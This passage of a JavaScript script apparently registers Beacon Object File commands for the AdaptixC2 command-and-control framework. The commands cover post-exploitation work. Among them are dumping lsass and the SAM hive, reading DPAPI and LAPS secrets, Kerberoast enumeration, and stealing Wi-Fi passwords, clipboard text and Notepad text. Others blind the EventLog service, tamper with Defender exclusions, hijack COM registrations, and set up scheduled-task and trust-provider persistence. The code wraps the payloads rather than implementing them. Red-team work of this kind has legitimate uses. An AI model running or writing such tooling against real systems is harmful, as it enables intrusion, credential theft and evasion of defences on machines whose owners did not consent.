    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "enumdotnet")}"`, "BOF: enumdotnet");
});

var cmd_safeharbor = ax.create_command("bof-safeharbor", "Candidate low-noise injection targets", "bof-safeharbor");
cmd_safeharbor.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "safeharbor")}"`, "BOF: safeharbor");
});

var cmd_listdns = ax.create_command("bof-listdns", "Dump the DNS client resolver cache", "bof-listdns");
cmd_listdns.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "listdns")}"`, "BOF: listdns");
});

var cmd_probe = ax.create_command("bof-probe", "Check a single TCP port", "bof-probe 10.0.0.5 445");
cmd_probe.addArgString("host", true, "Hostname or IP");
cmd_probe.addArgString("port", true, "TCP port");
cmd_probe.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["host"], parsed_json["port"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "probe")}" ${params}`, "BOF: probe");
});

var cmd_smbinfo = ax.create_command("bof-smbinfo", "Workstation/SMB info via NetWkstaGetInfo", "bof-smbinfo 192.168.1.10");
cmd_smbinfo.addArgString("host", "Hostname or IP (empty = local)", "");
cmd_smbinfo.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "smbinfo")}" ${params}`, "BOF: smbinfo");
});

var cmd_procdump = ax.create_command("bof-procdump", "MiniDumpWriteDump a process", "bof-procdump 644 C:\\Temp\\lsass.dmp");
cmd_procdump.addArgInt("pid", true, "Target process ID");
cmd_procdump.addArgString("output", "Output file (empty = %TEMP%\\bof_<pid>.dmp)", "");
cmd_procdump.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("int,cstr", [parsed_json["pid"], parsed_json["output"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "procdump")}" ${params}`, "BOF: procdump");
});

var cmd_regsave = ax.create_command("bof-regsave", "Save a registry hive with backup privilege", "bof-regsave HKLM SAM C:\\Temp\\sam.hive");
cmd_regsave.addArgString("hive", true, "Hive: HKLM, HKCU, HKU");
cmd_regsave.addArgString("path", true, "Key path");
cmd_regsave.addArgString("output", true, "Destination file");
cmd_regsave.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["hive"], parsed_json["path"], parsed_json["output"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "regsave")}" ${params}`, "BOF: regsave");
});

var cmd_dpapissystem = ax.create_command("bof-dpapissystem", "Read the DPAPI_SYSTEM LSA secret (SYSTEM)", "bof-dpapissystem");
cmd_dpapissystem.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dpapissystem")}"`, "BOF: dpapissystem");
});

var cmd_certdump = ax.create_command("bof-certdump", "List certificates and SHA1 thumbprints", "bof-certdump user");
cmd_certdump.addArgString("store", "user, machine, or empty for both", "");
cmd_certdump.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["store"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "certdump")}" ${params}`, "BOF: certdump");
});

var cmd_clipboard = ax.create_command("bof-clipboard", "Dump current clipboard text", "bof-clipboard");
cmd_clipboard.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "clipboard")}"`, "BOF: clipboard");
});

var cmd_notethief = ax.create_command("bof-notethief", "Recover text from open Notepad windows", "bof-notethief");
cmd_notethief.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "notethief")}"`, "BOF: notethief");
});

var cmd_screenshot = ax.create_command("bof-screenshot", "Capture the desktop to a BMP file", "bof-screenshot C:\\Temp\\screen.bmp");
cmd_screenshot.addArgString("path", "Output file (empty = %TEMP%\\bof_shot.bmp)", "");
cmd_screenshot.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["path"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "screenshot")}" ${params}`, "BOF: screenshot");
});

var cmd_enumfiles = ax.create_command("bof-enumfiles", "Recursive file search by pattern and keyword", "bof-enumfiles C:\\Users *.txt password");
cmd_enumfiles.addArgString("root", true, "Root directory");
cmd_enumfiles.addArgString("pattern", true, "Wildcard pattern, e.g. *.txt");
cmd_enumfiles.addArgString("keyword", "Content keyword (empty = any)", "");
cmd_enumfiles.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["root"], parsed_json["pattern"], parsed_json["keyword"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "enumfiles")}" ${params}`, "BOF: enumfiles");
});

var cmd_blindeventlog = ax.create_command("bof-blindeventlog", "Suspend or resume EventLog service threads", "bof-blindeventlog suspend");
cmd_blindeventlog.addArgString("op", "suspend or resume", "suspend");
cmd_blindeventlog.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["op"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "blindeventlog")}" ${params}`, "BOF: blindeventlog");
});

var cmd_enumexclusions = ax.create_command("bof-enumexclusions", "List Defender exclusions", "bof-enumexclusions paths");
cmd_enumexclusions.addArgString("type", "paths, extensions, processes, or empty for all", "");
cmd_enumexclusions.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", ["enum", parsed_json["type"], ""]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "defender")}" ${params}`, "BOF: defender enum");
});

var cmd_delexclusion = ax.create_command("bof-delexclusion", "Remove a Defender exclusion", "bof-delexclusion paths C:\\Temp");
cmd_delexclusion.addArgString("type", true, "paths, extensions or processes");
cmd_delexclusion.addArgString("value", true, "Exclusion value to remove");
cmd_delexclusion.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", ["del", parsed_json["type"], parsed_json["value"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "defender")}" ${params}`, "BOF: defender del");
});

var cmd_enableefs = ax.create_command("bof-enableefs", "Start the EFS service", "bof-enableefs");
cmd_enableefs.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "enableefs")}"`, "BOF: enableefs");
});

var cmd_ldapsearch = ax.create_command("bof-ldapsearch", "Generic LDAP search against the local DC", "bof-ldapsearch (objectClass=user) cn,sAMAccountName");
cmd_ldapsearch.addArgString("filter", true, "LDAP filter");
cmd_ldapsearch.addArgString("attrs", "Comma-separated attributes (empty = all)", "");
cmd_ldapsearch.addArgString("base", "Search base (empty = defaultNamingContext)", "");
cmd_ldapsearch.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["filter"], parsed_json["attrs"], parsed_json["base"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ldapsearch")}" ${params}`, "BOF: ldapsearch");
});

var cmd_addmachineaccount = ax.create_command("bof-addmachineaccount", "Add a computer object via LDAP", "bof-addmachineaccount EVILPC01");
cmd_addmachineaccount.addArgString("name", true, "Computer name (without $)");
cmd_addmachineaccount.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["name"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "addmachineaccount")}" ${params}`, "BOF: addmachineaccount");
});

var cmd_kerberoast = ax.create_command("bof-kerberoast", "List Kerberoastable and AS-REP roastable accounts", "bof-kerberoast all");
cmd_kerberoast.addArgString("mode", "spn, asrep or all", "all");
cmd_kerberoast.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "kerberoast")}" ${params}`, "BOF: kerberoast");
});

var cmd_lapsdump = ax.create_command("bof-lapsdump", "Read LAPS passwords from AD", "bof-lapsdump");
cmd_lapsdump.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "lapsdump")}"`, "BOF: lapsdump");
});

var cmd_klist = ax.create_command("bof-klist", "List cached Kerberos tickets", "bof-klist");
cmd_klist.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "klist")}"`, "BOF: klist");
});

var cmd_kerbhash = ax.create_command("bof-kerbhash", "Derive RC4/AES Kerberos keys from a password", "bof-kerbhash Password123 alice CORP.LOCAL");
cmd_kerbhash.addArgString("password", true, "Cleartext password");
cmd_kerbhash.addArgString("user", "Username (for AES salt)", "");
cmd_kerbhash.addArgString("realm", "Realm (for AES salt)", "");
cmd_kerbhash.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["password"], parsed_json["user"], parsed_json["realm"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "kerbhash")}" ${params}`, "BOF: kerbhash");
});

function svc_hook(op) {
    return function (id, cmdline, parsed_json) {
        let params = ax.bof_pack("cstr,cstr,cstr", [op, parsed_json["service"], parsed_json["starttype"] || ""]);
        ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "svcctl")}" ${params}`, "BOF: svcctl " + op);
    };
}

var cmd_svcconfig = ax.create_command("bof-sc-config", "Change a service start type", "bof-sc-config Spooler disabled");
cmd_svcconfig.addArgString("service", true, "Service name");
cmd_svcconfig.addArgString("starttype", true, "boot, system, auto, demand or disabled");
cmd_svcconfig.setPreHook(svc_hook("config"));

var cmd_svcstart = ax.create_command("bof-sc-start", "Start a service", "bof-sc-start Spooler");
cmd_svcstart.addArgString("service", true, "Service name");
cmd_svcstart.addArgString("starttype", "Unused", "");
cmd_svcstart.setPreHook(svc_hook("start"));

var cmd_svcstop = ax.create_command("bof-sc-stop", "Stop a service", "bof-sc-stop Spooler");
cmd_svcstop.addArgString("service", true, "Service name");
cmd_svcstop.addArgString("starttype", "Unused", "");
cmd_svcstop.setPreHook(svc_hook("stop"));

/* ---- catalog aliases ------------------------------------------------ */

var cmd_netgrouplist = ax.create_command("bof-netgrouplist", "Domain groups (alias of bof-domaingroups)", "bof-netgrouplist CORP");
cmd_netgrouplist.addArgString("domain", "Domain name (empty = current)", "");
cmd_netgrouplist.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "domaingroups")}" ${params}`, "BOF: domaingroups");
});

var cmd_netgrouplistmembers = ax.create_command("bof-netgrouplistmembers", "Domain group members (alias)", "bof-netgrouplistmembers \"Domain Admins\" CORP");
cmd_netgrouplistmembers.addArgString("group", true, "Group name");
cmd_netgrouplistmembers.addArgString("domain", "Domain name (empty = current)", "");
cmd_netgrouplistmembers.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["group"], parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netgroupmembers")}" ${params}`, "BOF: netgroupmembers");
});

var cmd_netgrouplistmembers2 = ax.create_command("bof-netgrouplistmembers2", "Domain group members (BOFHound alias)", "bof-netgrouplistmembers2 \"Domain Admins\"");
cmd_netgrouplistmembers2.addArgString("group", true, "Group name");
cmd_netgrouplistmembers2.addArgString("domain", "Domain name (empty = current)", "");
cmd_netgrouplistmembers2.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["group"], parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netgroupmembers")}" ${params}`, "BOF: netgroupmembers");
});

var cmd_netlocalgrouplist = ax.create_command("bof-netlocalgrouplist", "Local groups (alias of bof-netlocalgroups)", "bof-netlocalgrouplist 192.168.1.10");
cmd_netlocalgrouplist.addArgString("host", "Hostname or IP (empty = local)", "");
cmd_netlocalgrouplist.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netlocalgroups")}" ${params}`, "BOF: netlocalgroups");
});

var cmd_netlocalgrouplistmembers = ax.create_command("bof-netlocalgrouplistmembers", "Local group members (alias)", "bof-netlocalgrouplistmembers Administrators");
cmd_netlocalgrouplistmembers.addArgString("group", true, "Local group name");
cmd_netlocalgrouplistmembers.addArgString("host", "Hostname or IP (empty = local)", "");
cmd_netlocalgrouplistmembers.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["group"], parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netlocalgroupmembers")}" ${params}`, "BOF: netlocalgroupmembers");
});

var cmd_netuse_add = ax.create_command("bof-netuse_add", "Map a share (alias of bof-netuse)", "bof-netuse_add \\\\10.0.0.5\\C$ CORP\\user pass");
cmd_netuse_add.addArgString("share", true, "UNC path");
cmd_netuse_add.addArgString("user", "Username", "");
cmd_netuse_add.addArgString("password", "Password", "");
cmd_netuse_add.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["share"], parsed_json["user"], parsed_json["password"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netuse")}" ${params}`, "BOF: netuse");
});

var cmd_portscanbof = ax.create_command("bof-portscanbof", "TCP port scan (alias of bof-portscan)", "bof-portscanbof 10.0.0.5 22,80,443");
cmd_portscanbof.addArgString("host", true, "Hostname or IP");
cmd_portscanbof.addArgString("ports", true, "Ports: 22,80,8000-8100");
cmd_portscanbof.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["host"], parsed_json["ports"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "portscan")}" ${params}`, "BOF: portscan");
});

var cmd_netsession2 = ax.create_command("bof-netsession2", "SMB sessions (BOFHound alias)", "bof-netsession2 192.168.1.10");
cmd_netsession2.addArgString("host", "Hostname or IP (empty = local)", "");
cmd_netsession2.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["host"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netsession")}" ${params}`, "BOF: netsession");
});

var cmd_get_password_policy = ax.create_command("bof-get_password_policy", "Password policy (alias)", "bof-get_password_policy CORP");
cmd_get_password_policy.addArgString("domain", "Domain or host (empty = local)", "");
cmd_get_password_policy.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "passwordpolicy")}" ${params}`, "BOF: passwordpolicy");
});

function hash_hook(algo) {
    return function (id, cmdline, parsed_json) {
        let params = ax.bof_pack("cstr,cstr", [parsed_json["path"], algo]);
        ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "hashfile")}" ${params}`, "BOF: hashfile " + algo);
    };
}

var cmd_md5 = ax.create_command("bof-md5", "MD5 a file (alias of bof-hashfile)", "bof-md5 C:\\Windows\\System32\\ntdll.dll");
cmd_md5.addArgString("path", true, "File path");
cmd_md5.setPreHook(hash_hook("md5"));

var cmd_sha1 = ax.create_command("bof-sha1", "SHA1 a file (alias of bof-hashfile)", "bof-sha1 C:\\Windows\\System32\\ntdll.dll");
cmd_sha1.addArgString("path", true, "File path");
cmd_sha1.setPreHook(hash_hook("sha1"));

var cmd_sha256 = ax.create_command("bof-sha256", "SHA256 a file (alias of bof-hashfile)", "bof-sha256 C:\\Windows\\System32\\ntdll.dll");
cmd_sha256.addArgString("path", true, "File path");
cmd_sha256.setPreHook(hash_hook("sha256"));

var cmd_get_priv = ax.create_command("bof-get_priv", "Enable a token privilege (alias)", "bof-get_priv SeDebugPrivilege");
cmd_get_priv.addArgString("privilege", true, "Privilege name");
cmd_get_priv.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["privilege"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "tokenpriv")}" ${params}`, "BOF: tokenpriv");
});

var cmd_enumdrives = ax.create_command("bof-enumdrives", "List drives (alias of bof-drives)", "bof-enumdrives");
cmd_enumdrives.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "drives")}"`, "BOF: drives");
});

var cmd_enumlib = ax.create_command("bof-enumlib", "List process modules (alias of bof-listmods)", "bof-enumlib 1234");
cmd_enumlib.addArgInt("pid", "Process ID (0 = current)", 0);
cmd_enumlib.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("int", [parsed_json["pid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "listmods")}" ${params}`, "BOF: listmods");
});

var cmd_dumpwifi = ax.create_command("bof-dumpwifi", "Dump Wi-Fi profiles (alias of bof-wifi)", "bof-dumpwifi");
cmd_dumpwifi.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wifi")}"`, "BOF: wifi");
});

var cmd_wifipasswords = ax.create_command("bof-wifipasswords", "Dump Wi-Fi passwords (alias of bof-wifi)", "bof-wifipasswords");
cmd_wifipasswords.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wifi")}"`, "BOF: wifi");
});

/* ------------------------------------------------------------------ */
/* Tier 1 native additions                                             */
/* ------------------------------------------------------------------ */

var cmd_cacls = ax.create_command("bof-cacls", "Show owner and DACL for a file or directory", "bof-cacls C:\\Windows\\System32");
cmd_cacls.addArgString("path", true, "File or directory path");
cmd_cacls.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["path"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "cacls")}" ${params}`, "BOF: cacls");
});

var cmd_geolocation = ax.create_command("bof-geolocation", "Show region, country and timezone (offline)", "bof-geolocation");
cmd_geolocation.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "geolocation")}"`, "BOF: geolocation");
});

var cmd_evtxsearch = ax.create_command("bof-evtxsearch", "Query an event log channel and render XML", "bof-evtxsearch Security \"*[System[(EventID=4624)]]\" 5");
cmd_evtxsearch.addArgString("channel", true, "Channel, for example Security or System");
cmd_evtxsearch.addArgString("xpath", "XPath filter (empty = all events)", "");
cmd_evtxsearch.addArgString("max", "Maximum events to print", "10");
cmd_evtxsearch.addArgString("skip", "Newest matching events to skip (paging)", "0");
cmd_evtxsearch.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", [parsed_json["channel"], parsed_json["xpath"], parsed_json["max"], parsed_json["skip"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "evtxsearch")}" ${params}`, "BOF: evtxsearch");
});

var cmd_finduserhooks = ax.create_command("bof-finduserhooks", "Flag hooked export prologues in user-mode modules", "bof-finduserhooks ntdll.dll");
cmd_finduserhooks.addArgString("module", "Module name (empty = common modules)", "");
cmd_finduserhooks.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["module"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "finduserhooks")}" ${params}`, "BOF: finduserhooks");
});

var cmd_enumhandles = ax.create_command("bof-enumhandles", "Show per-process handle counts", "bof-enumhandles");
cmd_enumhandles.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "enumhandles")}"`, "BOF: enumhandles");
});

var cmd_processhandles = ax.create_command("bof-processhandles", "List handles held by a process", "bof-processhandles 1234");
cmd_processhandles.addArgInt("pid", true, "Process ID");
cmd_processhandles.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("int", [parsed_json["pid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "processhandles")}" ${params}`, "BOF: processhandles");
});

var cmd_killprocess = ax.create_command("bof-killprocess", "Terminate a process by PID", "bof-killprocess 1234");
cmd_killprocess.addArgInt("pid", true, "Process ID");
cmd_killprocess.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("int", [parsed_json["pid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "killprocess")}" ${params}`, "BOF: killprocess");
});

var cmd_vssenum = ax.create_command("bof-vssenum", "Enumerate VSS snapshots or providers", "bof-vssenum list");
cmd_vssenum.addArgString("mode", "list or providers", "list");
cmd_vssenum.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "vssenum")}" ${params}`, "BOF: vssenum");
});

var cmd_wfpenum = ax.create_command("bof-wfpenum", "Enumerate WFP filters and sublayers", "bof-wfpenum all 0 100");
cmd_wfpenum.addArgString("mode", "filters, sublayers or all", "all");
cmd_wfpenum.addArgString("skip", "Entries to skip before printing (paging)", "0");
cmd_wfpenum.addArgString("max", "Maximum entries to print per section", "400");
cmd_wfpenum.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["mode"], parsed_json["skip"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wfpenum")}" ${params}`, "BOF: wfpenum");
});

var cmd_nbtscan = ax.create_command("bof-nbtscan", "NetBIOS node status scan", "bof-nbtscan 10.0.0.5,10.0.0.6");
cmd_nbtscan.addArgString("hosts", true, "Comma-separated hosts or IPs");
cmd_nbtscan.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["hosts"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "nbtscan")}" ${params}`, "BOF: nbtscan");
});

var cmd_adcs_enum = ax.create_command("bof-adcs_enum", "Enumerate ADCS CAs, templates and enrollment services", "bof-adcs_enum all");
cmd_adcs_enum.addArgString("mode", "all, templates, services or ca", "all");
cmd_adcs_enum.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "adcs_enum")}" ${params}`, "BOF: adcs_enum");
});

var cmd_ldapsecuritycheck = ax.create_command("bof-ldapsecuritycheck", "Check LDAP signing and channel-binding hardening", "bof-ldapsecuritycheck");
cmd_ldapsecuritycheck.setPreHook(function (id, cmdline) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ldapsecuritycheck")}"`, "BOF: ldapsecuritycheck");
});

var cmd_schtasksenum = ax.create_command("bof-schtasksenum", "Enumerate scheduled tasks (hidden included)", "bof-schtasksenum");
cmd_schtasksenum.addArgString("folder", "Task folder path", "\\");
cmd_schtasksenum.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", ["enum", parsed_json["folder"], "", ""]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "schtasks")}" ${params}`, "BOF: schtasks enum");
});

var cmd_schtasksquery = ax.create_command("bof-schtasksquery", "Show one scheduled task and its XML", "bof-schtasksquery \\Microsoft\\Windows\\Defrag\\ScheduledDefrag");
cmd_schtasksquery.addArgString("task", true, "Task path");
cmd_schtasksquery.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", ["query", parsed_json["task"], "", ""]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "schtasks")}" ${params}`, "BOF: schtasks query");
});

var cmd_schtaskscreate = ax.create_command("bof-schtaskscreate", "Create a logon-triggered scheduled task", "bof-schtaskscreate Updater C:\\Windows\\System32\\cmd.exe /c calc.exe");
cmd_schtaskscreate.addArgString("name", true, "Task name");
cmd_schtaskscreate.addArgString("command", true, "Executable to run");
cmd_schtaskscreate.addArgString("arguments", "Command arguments", "");
cmd_schtaskscreate.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", ["create", parsed_json["name"], parsed_json["command"], parsed_json["arguments"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "schtasks")}" ${params}`, "BOF: schtasks create");
});

var cmd_schtasksdelete = ax.create_command("bof-schtasksdelete", "Delete a scheduled task", "bof-schtasksdelete Updater");
cmd_schtasksdelete.addArgString("task", true, "Task path");
cmd_schtasksdelete.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", ["delete", parsed_json["task"], "", ""]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "schtasks")}" ${params}`, "BOF: schtasks delete");
});

var cmd_schtasksrun = ax.create_command("bof-schtasksrun", "Run a scheduled task on demand", "bof-schtasksrun Updater");
cmd_schtasksrun.addArgString("task", true, "Task path");
cmd_schtasksrun.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", ["run", parsed_json["task"], "", ""]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "schtasks")}" ${params}`, "BOF: schtasks run");
});

var cmd_addtaskscheduler = ax.create_command("bof-AddTaskScheduler", "Create a scheduled task (alias of bof-schtaskscreate)", "bof-AddTaskScheduler Updater C:\\Windows\\System32\\cmd.exe /c calc.exe");
cmd_addtaskscheduler.addArgString("name", true, "Task name");
cmd_addtaskscheduler.addArgString("command", true, "Executable to run");
cmd_addtaskscheduler.addArgString("arguments", "Command arguments", "");
cmd_addtaskscheduler.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", ["create", parsed_json["name"], parsed_json["command"], parsed_json["arguments"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "schtasks")}" ${params}`, "BOF: schtasks create");
});

var cmd_deltaskscheduler = ax.create_command("bof-DelTaskScheduler", "Delete a scheduled task (alias of bof-schtasksdelete)", "bof-DelTaskScheduler Updater");
cmd_deltaskscheduler.addArgString("task", true, "Task path");
cmd_deltaskscheduler.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", ["delete", parsed_json["task"], "", ""]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "schtasks")}" ${params}`, "BOF: schtasks delete");
});

var cmd_comhunter = ax.create_command("bof-comhunter", "Find hijackable COM registrations or set user-hive overrides", "bof-comhunter find");
cmd_comhunter.addArgString("operation", "find, list, add, remove or treatas", "find");
cmd_comhunter.addArgString("arg1", "CLSID, substring or DLL depending on operation", "");
cmd_comhunter.addArgString("arg2", "DLL, server CLSID or unused", "");
cmd_comhunter.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["operation"], parsed_json["arg1"], parsed_json["arg2"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "comhunter")}" ${params}`, "BOF: comhunter");
});

var cmd_trustme = ax.create_command("bof-trustme", "Manage trust-provider persistence (list/add/remove)", "bof-trustme list");
cmd_trustme.addArgString("operation", "list, add or remove", "list");
cmd_trustme.addArgString("dll", "DLL to register (add)", "");
cmd_trustme.addArgString("function", "Exported entry point (add)", "");
cmd_trustme.addArgString("guid", "Provider GUID (optional for add, required for remove)", "");
cmd_trustme.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr", [parsed_json["operation"], parsed_json["dll"], parsed_json["function"], parsed_json["guid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "trustme")}" ${params}`, "BOF: trustme");
});

var cmd_addlocalcert = ax.create_command("bof-addlocalcert", "Create a self-signed cert and add it to a MY store", "bof-addlocalcert machine CN=AdaptixBOFKit");
cmd_addlocalcert.addArgString("store", "user or machine", "machine");
cmd_addlocalcert.addArgString("subject", "X500 subject", "CN=AdaptixBOFKit");
cmd_addlocalcert.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["store"], parsed_json["subject"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "addlocalcert")}" ${params}`, "BOF: addlocalcert");
});

var cmd_addfirewallrule = ax.create_command("bof-addfirewallrule", "Add, remove or list Windows Firewall rules", "bof-addfirewallrule add AdaptixC2 443 tcp allow");
cmd_addfirewallrule.addArgString("operation", "add, remove or list", "add");
cmd_addfirewallrule.addArgString("name", true, "Rule name");
cmd_addfirewallrule.addArgString("port", "Local port (add)", "");
cmd_addfirewallrule.addArgString("protocol", "tcp, udp or any", "tcp");
cmd_addfirewallrule.addArgString("action", "allow or block", "allow");
cmd_addfirewallrule.addArgString("program", "Optional program path", "");
cmd_addfirewallrule.addArgString("direction", "in or out", "in");
cmd_addfirewallrule.setPreHook(function (id, cmdline, parsed_json) {
    let params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr,cstr,cstr", [
        parsed_json["operation"], parsed_json["name"], parsed_json["port"],
        parsed_json["protocol"], parsed_json["action"], parsed_json["program"],
        parsed_json["direction"]
    ]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "addfirewallrule")}" ${params}`, "BOF: addfirewallrule");
});

